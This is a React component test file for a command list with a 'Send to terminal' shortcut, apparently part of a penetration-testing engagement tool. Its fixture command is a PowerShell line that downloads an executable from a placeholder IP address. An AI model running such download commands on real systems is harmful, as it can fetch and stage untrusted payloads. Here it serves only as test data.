import { act, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { MemoryRouter } from "react-router";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { CommandList } from "../../../features/checklist/CommandList/CommandList";
import { commandText } from "../../../features/commands/filledCommand";
import { TerminalEngagementContext } from "../../../features/terminal/sendToTerminal";
import { useTerminalPanelStore } from "../../../features/terminal/useTerminalPanelStore";
import { setOs, SHORTCUTS } from "../../../lib/shortcuts";
import { TooltipProvider } from "../../../ui";
import { usePageShortcutsStore } from "../../../ui/pageShortcuts";

const CMD = commandText({ id: "c1", title: "Fetch it", text: "iwr -Uri http://192.0.2.9/zz.exe -OutFile zz.exe" });

function list({ terminal = true }: { terminal?: boolean } = {}) {
  const inner = <CommandList commands={[CMD]} />;
  return render(
    <TooltipProvider>
      <MemoryRouter>
        {terminal ? <TerminalEngagementContext value="e1">{inner}</TerminalEngagementContext> : inner}
      </MemoryRouter>
    </TooltipProvider>,
  );
}

const groups = () => usePageShortcutsStore.getState().surfaces.map((g) => g.title);

beforeEach(() => {
  setOs("mac");
  usePageShortcutsStore.setState({ surfaces: [] });
});
afterEach(() => vi.restoreAllMocks());

describe("CommandList Send to terminal (RAV-89)", () => {
  it("⌘↵ in a block sends its command, and the page lists the key under Command blocks while the list is shown", async () => {
    const send = vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    const user = userEvent.setup();
    const view = list();
    expect(usePageShortcutsStore.getState().surfaces).toEqual([
      expect.objectContaining({ title: "Command blocks", hints: [expect.objectContaining({ keys: SHORTCUTS.sendToTerminal })] }),
    ]);
    act(() => screen.getByRole("button", { name: "Copy command: Fetch it" }).focus());
    await user.keyboard("{Meta>}{Enter}{/Meta}");
    expect(send).toHaveBeenCalledWith("e1", null, CMD.copied);
    view.unmount();
    expect(groups()).toEqual([]);
  });

  it("without a terminal panel there is no Send and no key listed", () => {
    list({ terminal: false });
    expect(screen.queryByRole("button", { name: /^Send to terminal/ })).toBeNull();
    expect(groups()).toEqual([]);
  });

  it("several lists on a page list the key once", () => {
    vi.spyOn(useTerminalPanelStore.getState(), "sendToTerminal").mockResolvedValue();
    list();
    list();
    expect(groups()).toEqual(["Command blocks"]);
  });
});
